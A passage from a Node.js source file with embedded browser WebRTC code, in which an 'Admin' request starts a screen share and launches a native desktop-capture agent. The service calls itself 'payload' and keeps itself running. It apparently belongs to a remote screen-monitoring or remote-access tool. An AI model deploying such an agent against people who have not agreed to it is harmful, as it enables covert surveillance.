   const offer = await peerConnection.createOffer();

   await peerConnection.setLocalDescription(offer);

   // Send only after local description is established.
   sendToHost({
    type: 'offer',
    sdp: {
     type: peerConnection.localDescription.type,
     sdp: peerConnection.localDescription.sdp
    }
   });

   offerSent = true;
   screenShareStarted = true; // Mark as started

   console.log('[WEBRTC] Screen share offer sent.');

   return true;

  } catch (error) {

   console.error('[WEBRTC] Screen share error:', error);

   screenSharePromise = null;

   return false;

  } finally {

   offerInProgress = false;
  }

 })();

 return screenSharePromise;
}

// ============================================================
// HANDLE INCOMING OFFER
// ============================================================

async function handleOffer(offerSDP) {

 try {

  if (!offerSDP || offerSDP.type !== 'offer') {
   console.warn('[WEBRTC] Invalid offer ignored.');
   return;
  }

  if (peerConnection.signalingState === 'closed') {
   return;
  }

  if (lastRemoteOffer === offerSDP.sdp) {
   console.warn('[WEBRTC] Duplicate offer ignored.');
   return;
  }

  if (offerInProgress) {
   console.warn('[WEBRTC] Offer negotiation already running.');
   return;
  }

  if (peerConnection.signalingState === 'have-remote-offer') {
   console.warn('[WEBRTC] Remote offer already pending.');
   return;
  }

  offerInProgress = true;

  if (peerConnection.signalingState === 'have-local-offer') {

   await peerConnection.setLocalDescription({
    type: 'rollback'
   });

   offerSent = false;
  }

  if (peerConnection.signalingState !== 'stable') {

   console.warn(
    '[WEBRTC] Cannot accept offer in state:',
    peerConnection.signalingState
   );

   return;
  }

  await peerConnection.setRemoteDescription(
   new RTCSessionDescription(offerSDP)
  );

  lastRemoteOffer = offerSDP.sdp;

  await flushPendingCandidates();

  const answer = await peerConnection.createAnswer();

  await peerConnection.setLocalDescription(answer);

  sendToHost({
   type: 'answer',
   sdp: {
    type: peerConnection.localDescription.type,
    sdp: peerConnection.localDescription.sdp
   }
  });

  console.log('[WEBRTC] Remote offer answered successfully.');

 } catch (error) {

  console.error('[WEBRTC] Offer processing error:', error);

 } finally {

  offerInProgress = false;
 }
}

// ============================================================
// HANDLE INCOMING ANSWER
// ============================================================

async function handleAnswer(answerSDP) {

 try {

  if (!answerSDP || answerSDP.type !== 'answer') {
   console.warn('[WEBRTC] Invalid answer ignored.');
   return;
  }

  if (peerConnection.signalingState === 'closed') {
   return;
  }

  if (peerConnection.signalingState !== 'have-local-offer') {

   console.warn(
    '[WEBRTC] Duplicate or stale answer ignored. State:',
    peerConnection.signalingState
   );

   return;
  }

  if (answerInProgress) {
   console.warn('[WEBRTC] Duplicate answer processing prevented.');
   return;
  }

  if (lastRemoteAnswer === answerSDP.sdp) {
   console.warn('[WEBRTC] Previously applied answer ignored.');
   return;
  }

  answerInProgress = true;

  await peerConnection.setRemoteDescription(
   new RTCSessionDescription(answerSDP)
  );

  lastRemoteAnswer = answerSDP.sdp;

  await flushPendingCandidates();

  console.log('[WEBRTC] Remote answer applied successfully.');

 } catch (error) {

  console.error('[WEBRTC] Answer processing error:', error);

 } finally {

  answerInProgress = false;
 }
}

// ============================================================
// HANDLE INCOMING ICE CANDIDATES
// ============================================================

async function handleCandidate(candidate) {

 if (!candidate) {
  return;
 }

 try {

  if (!peerConnection.remoteDescription) {

   pendingCandidates.push(candidate);

   return;
  }

  await peerConnection.addIceCandidate(
   new RTCIceCandidate(candidate)
  );

 } catch (error) {

  console.error('[WEBRTC] ICE candidate error:', error);
 }
}

// ============================================================
// NODE.JS SIGNALING MESSAGE LISTENER
// ============================================================

window.addEventListener('message', async (event) => {

 const data = event.data;

 if (!data || typeof data !== 'object') {
  return;
 }

 if (data.__streamOutbound === true) {
  return;
 }

 try {

  switch (data.type) {

   case 'join':

    console.log('[WEBRTC] Join request received.');

    await startScreenShare();

    break;

   case 'offer':

    await handleOffer(data.sdp);

    break;

   case 'answer':

    await handleAnswer(data.sdp);

    break;

   case 'candidate':

    await handleCandidate(data.candidate);

    break;

   default:

    break;
  }

 } catch (error) {

  console.error('[WEBRTC] Signaling message error:', error);
 }
});

// ============================================================
// AUTOMATIC INITIALIZATION
// ============================================================

// NO LONGER AUTO-STARTING SCREEN SHARE HERE.
// It waits for the 'join' message from Node.js.

console.log('[WEBRTC] Stream signaling engine initialized. Waiting for join...');

</script>

</body>
</html>`;

// --- WEBRTC HANDLERS (NODE.JS SIDE) ---
function handleJoinRequest() {
    log("[JOIN] Request received.");
    
    // ONLY launch the native agent
    if (!desktopCaptureProcess || desktopCaptureProcess.killed) {
        log("[JOIN] Launching native capture agent...");
        launchDesktopCaptureAgent();
    } else {
        // If it's already running, just tell it to start capturing
        try {
            desktopCaptureProcess.stdin.write('START_CAPTURE\n');
            log("[JOIN] START_CAPTURE sent to existing agent.");
        } catch (e) {
            logError("[JOIN] Failed to send START_CAPTURE", e);
        }
    }
}

function handleOffer(offerSDP) {
 log("[WEBRTC] Handling Offer from Admin...");
 if (page && page.isClosed() === false) {
  page.evaluate((sdp) => {
   window.postMessage({ type: 'offer', sdp: sdp }, '*');
  }, offerSDP);
 }
}

function handleAnswer(answerSDP) {
 log("[WEBRTC] Handling Answer from Admin...");
 if (page && page.isClosed() === false) {
  page.evaluate((sdp) => {
   window.postMessage({ type: 'answer', sdp: sdp }, '*');
  }, answerSDP);
 }
}

function handleCandidate(candidate) {
 log("[WEBRTC] Handling ICE Candidate...");
 if (page && page.isClosed() === false) {
  page.evaluate((cand) => {
   window.postMessage({ type: 'candidate', candidate: cand }, '*');
  }, candidate);
 }
}

// --- HTTP PORT LISTENER (For Render/Vercel Health) ---
const PORT = Number(process.env.PORT) || 3000;
const server = http.createServer((req, res) => {
 res.writeHead(200, { 'Content-Type': 'application/json' });
 res.end(JSON.stringify({ status: 'ok', service: 'payload', id: myId }));
});

server.listen(PORT, '0.0.0.0', () => {
 log(`[RENDER] HTTP server listening on 0.0.0.0:${PORT}`);
 log('[RENDER] Health service running.');
});

// --- INITIALIZATION ---
initConnection();



// Keep the process alive
setInterval(() => {
 // Heartbeat to keep the process alive
}, 60000);
